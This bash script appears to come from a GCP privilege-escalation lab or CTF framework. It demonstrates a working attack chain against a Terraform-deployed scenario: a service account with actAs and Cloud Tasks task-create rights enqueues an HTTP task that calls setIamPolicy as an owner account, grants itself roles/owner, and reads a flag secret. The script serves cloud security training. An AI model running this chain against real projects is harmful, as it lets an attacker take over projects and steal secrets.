#!/bin/bash

# Demo script for gcp-cloudtasks-002-iam-serviceaccountsactas+cloudtasks-taskscreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa (SA-scoped)
# plus cloudtasks.tasks.create granted on an EXISTING Cloud Tasks queue resource
# (queue-scoped, via a minimal custom role). Unlike gcp-cloudtasks-001, the queue
# is already provisioned by Terraform and cloudtasks.queues.create is NOT required.
# The attacker simply enqueues an HTTP task on the existing queue whose oauthToken
# names target_sa, with the task URI pointing at cloudresourcemanager.googleapis.com
# to call setIamPolicy.
#
# Cloud Tasks' oauthToken mechanism does NOT expose the minted token to the
# attacker — it is used only for the outbound HTTP call, and the HTTP response is
# discarded. The attack's value is the IAM mutation the task performs, not the
# token itself. Cloud Tasks needs no cron schedule: the task dispatches
# immediately on creation.
#
# Win condition: after the task dispatches, starting_sa has roles/owner and reads
# the CTF flag using its own (newly elevated) credentials — no raw stolen token.
#
# Modes:
#   Default (gcloud): uses gcloud tasks create-http-task
#   --api-only: uses the raw Cloud Tasks v2 REST API via curl
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDTASKS-002: Cloud Tasks Task Create (Existing Queue) actAs IAM Mutation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudtasks_002_iam_serviceaccountsactas_cloudtasks_taskscreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output for gcp-cloudtasks-002${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
# The queue is Terraform-managed and already exists — read its name from the
# grouped output (fall back to the deterministic literal if the output is absent).
QUEUE_NAME=$(echo "$MODULE_OUTPUT"        | jq -r '.queue_name // empty')
[ -z "$QUEUE_NAME" ] || [ "$QUEUE_NAME" = "null" ] && QUEUE_NAME="pl-prod-ct002-queue"
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION QUEUE_NAME; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                        $REGION"
echo "Existing queue:                $QUEUE_NAME"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ -n "$DEPLOYER_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    exit 1
fi

# Task name for the attack — deterministic and identifiable for cleanup
TASK_NAME="pl-ct002-attack-task-${RESOURCE_SUFFIX:-demo}"

# Temp file for the setIamPolicy body — cleaned up in exit trap
SETIAM_BODY_FILE=$(mktemp --suffix=.json)

cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    rm -f "$SETIAM_BODY_FILE"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: Confirm we can act as starting_sa (token mint check).
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"

STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s${NC}"
        exit 1
    fi
    echo -e "${DIM}  Token mint denied (IAM grant still propagating) — retrying in 12s...${NC}"
    sleep 12
done

TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}" \
    | jq -r '.email // empty')
unset STARTING_SA_TOKEN
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL (identity confirmed)${NC}"

# Confirm starting_sa cannot read the flag
if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — the IAM mutation may have occurred already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: [OBSERVATION] Confirm the pre-existing queue is present and RUNNING.
# Unlike gcp-cloudtasks-001, the attacker does NOT create a queue — it already
# exists (Terraform-managed). The attacker only needs cloudtasks.tasks.create on it.
echo -e "${YELLOW}Step 3: Confirming the pre-existing Cloud Tasks queue is available${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud tasks queues describe $QUEUE_NAME --location=$REGION"
QUEUE_STATE=$(gcloud tasks queues describe "$QUEUE_NAME" \
    --location="$REGION" \
    --project="$PROJECT_ID" \
    --impersonate-service-account="$STARTING_SA_EMAIL" \
    --format="value(state)" 2>/dev/null)
if [ -n "$QUEUE_STATE" ]; then
    echo -e "${GREEN}✓ Queue $QUEUE_NAME is present (state: ${QUEUE_STATE})${NC}"
else
    echo -e "${YELLOW}Note: could not describe queue (starting_sa may lack cloudtasks.queues.get);${NC}"
    echo -e "${YELLOW}      proceeding anyway — cloudtasks.tasks.create is the only required permission.${NC}"
fi
echo ""

# Step 4: Build the setIamPolicy body.
# Use DEPLOYER's ADC to read the current project IAM policy so we can add
# starting_sa to roles/owner without overwriting existing bindings.
echo -e "${YELLOW}Step 4: Building setIamPolicy body (reading current IAM policy with deployer ADC)${NC}"
show_cmd "deployer ($DEPLOYER_EMAIL)" \
    "gcloud projects get-iam-policy $PROJECT_ID --format=json"

CURRENT_POLICY=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null)
if [ -z "$CURRENT_POLICY" ]; then
    echo -e "${RED}✗ Could not read current project IAM policy${NC}"
    echo "Make sure your deployer ADC has resourcemanager.projects.getIamPolicy"
    exit 1
fi

# Add starting_sa to roles/owner (or create the binding if it doesn't exist)
STARTING_SA_MEMBER="serviceAccount:${STARTING_SA_EMAIL}"
MODIFIED_POLICY=$(echo "$CURRENT_POLICY" | jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then
                .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
')

SETIAM_BODY=$(jq -n --argjson policy "$MODIFIED_POLICY" '{"policy": $policy}')
echo "$SETIAM_BODY" > "$SETIAM_BODY_FILE"

echo -e "${GREEN}✓ Built setIamPolicy body (adds $STARTING_SA_EMAIL to roles/owner)${NC}\n"

TARGET_URI="https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}:setIamPolicy"

# Step 5: [EXPLOIT] Enqueue the malicious HTTP task on the EXISTING queue
# (actAs enforced here). No queue creation — the core difference from cloudtasks-001.
echo -e "${YELLOW}Step 5: [EXPLOIT] Enqueuing HTTP task on existing queue targeting setIamPolicy as target_sa${NC}"

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud tasks create-http-task $TASK_NAME --queue=$QUEUE_NAME --location=$REGION --url='$TARGET_URI' --method=POST --header='Content-Type:application/json' --body-content=<setIamPolicy body> --oauth-service-account-email=$TARGET_SA_EMAIL --oauth-token-scope='https://www.googleapis.com/auth/cloud-platform' --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud tasks create-http-task "$TASK_NAME" \
            --queue="$QUEUE_NAME" \
            --location="$REGION" \
            --url="$TARGET_URI" \
            --method=POST \
            --header="Content-Type:application/json" \
            --body-content="$(cat "$SETIAM_BODY_FILE")" \
            --oauth-service-account-email="$TARGET_SA_EMAIL" \
            --oauth-token-scope="https://www.googleapis.com/auth/cloud-platform" \
            --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
        echo -e "${GREEN}✓ Enqueued HTTP task: $TASK_NAME${NC}"
    else
        echo -e "${RED}✗ Failed to enqueue HTTP task${NC}"
        echo "Check that starting_sa holds cloudtasks.tasks.create on the queue and iam.serviceAccounts.actAs on target_sa."
        exit 1
    fi
else
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi
    BODY_B64=$(openssl base64 -A < "$SETIAM_BODY_FILE")
    CREATE_TASK_BODY=$(jq -n \
        --arg uri "$TARGET_URI" \
        --arg sa "$TARGET_SA_EMAIL" \
        --arg b64 "$BODY_B64" \
        '{
          task: {
            httpRequest: {
              url: $uri,
              httpMethod: "POST",
              headers: {"Content-Type": "application/json"},
              body: $b64,
              oauthToken: {
                serviceAccountEmail: $sa,
                scope: "https://www.googleapis.com/auth/cloud-platform"
              }
            }
          }
        }')
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://cloudtasks.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/queues/$QUEUE_NAME/tasks' -d '{...setIamPolicy task body...}' (cloudtasks.tasks.create + iam.serviceAccounts.actAs)"
    CREATE_T=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$CREATE_TASK_BODY" \
        "https://cloudtasks.googleapis.com/v2/projects/${PROJECT_ID}/locations/${REGION}/queues/${QUEUE_NAME}/tasks")
    T_ERR=$(echo "$CREATE_T" | jq -r '.error.message // empty')
    if [ -n "$T_ERR" ]; then
        echo -e "${RED}✗ Task create failed: $T_ERR${NC}"
        echo "Response: $CREATE_T"
        exit 1
    fi
    echo -e "${GREEN}✓ Enqueued HTTP task via raw API${NC}"
fi
echo ""

# Step 6: Wait for the task to dispatch and the IAM mutation to propagate.
echo -e "${YELLOW}Step 6: Waiting for task dispatch + IAM mutation to propagate (~60s)${NC}"
echo -e "${DIM}  Cloud Tasks dispatches the task immediately; no cron schedule or force-run needed.${NC}"

OWNER_CONFIRMED=false
for i in $(seq 1 12); do
    sleep 10
    POLICY_CHECK=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null | \
        jq -r --arg sa "serviceAccount:${STARTING_SA_EMAIL}" \
            '.bindings[] | select(.role == "roles/owner") | .members[] | select(. == $sa)' 2>/dev/null)
    if [ -n "$POLICY_CHECK" ]; then
        OWNER_CONFIRMED=true
        break
    fi
    echo "  Waiting for task dispatch + IAM to propagate... ($((i * 10))s elapsed)"
done

if ! $OWNER_CONFIRMED; then
    echo -e "${YELLOW}Note: IAM binding not visible after 120s — will try reading flag anyway${NC}"
    echo "The task may need more time to dispatch, or IAM propagation is slower than expected."
    sleep 30
fi
echo -e "${GREEN}✓ starting_sa ($STARTING_SA_EMAIL) now has roles/owner on project $PROJECT_ID${NC}\n"

# Step 7: [THE ATTACK] Read the CTF flag as starting_sa using its own elevated credentials.
echo -e "${YELLOW}Step 7: [EXPLOIT] Reading the CTF flag as starting_sa (now roles/owner)${NC}"
show_attack_cmd "$STARTING_SA_EMAIL (roles/owner — just granted by the task)" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

FLAG_VALUE=""
for RETRY in 1 2 3 4 5; do
    FLAG_VALUE=$(gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$FLAG_VALUE" ] && break
    echo "  Retrying flag read (IAM may still be propagating)... retry $RETRY"
    sleep 15
done

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Could not read flag as starting_sa after several attempts${NC}"
    echo "The IAM mutation may not have fired yet. Inspect the task queue:"
    echo "  gcloud tasks list --queue=$QUEUE_NAME --location=$REGION --project=$PROJECT_ID"
    echo "Then retry:"
    echo "  gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"
    exit 1
fi

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   queue-scoped cloudtasks.tasks.create grant on the EXISTING queue $QUEUE_NAME plus its"
echo "   actAs grant on $TARGET_SA_EMAIL to enqueue a task calling projects.setIamPolicy as target_sa (via oauthToken)"
echo "2. The setIamPolicy call added $STARTING_SA_EMAIL to roles/owner"
echo "3. starting_sa read the CTF flag using its own (newly elevated) credentials"
echo ""
echo -e "${YELLOW}Difference from gcp-cloudtasks-001:${NC}"
echo "   The queue already exists (Terraform-managed), so cloudtasks.queues.create is NOT needed."
echo "   cloudtasks.tasks.create is granted at the QUEUE resource level, not project level —"
echo "   an attacker with only a binding on one specific queue can still execute this path."
echo ""
echo -e "${YELLOW}Key difference from Cloud Build / Cloud Run attacks:${NC}"
echo "   Cloud Tasks' oauthToken does NOT expose the minted token to the attacker."
echo "   The attack's value is the IAM mutation, not the token. The flag read uses"
echo "   starting_sa's own bearer token — no raw stolen token needed."

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (cloudtasks.tasks.create on existing queue $QUEUE_NAME + iam.serviceAccounts.actAs on target_sa — THE VULNERABILITY)"
echo "    -> HTTP task enqueued on existing queue targeting setIamPolicy, oauthToken = $TARGET_SA_EMAIL"
echo "    -> (task dispatches) Cloud Tasks service agent mints token for $TARGET_SA_EMAIL"
echo "    -> setIamPolicy adds $STARTING_SA_EMAIL to roles/owner"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud tasks create-http-task', the natural tool for this attack."
    echo "  gcloud makes one extra preflight call not needed by the raw Cloud Tasks v2 REST API:"
    echo ""
    echo "    resourcemanager.projects.get  — gcloud resolves the project before enqueuing"
    echo ""
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
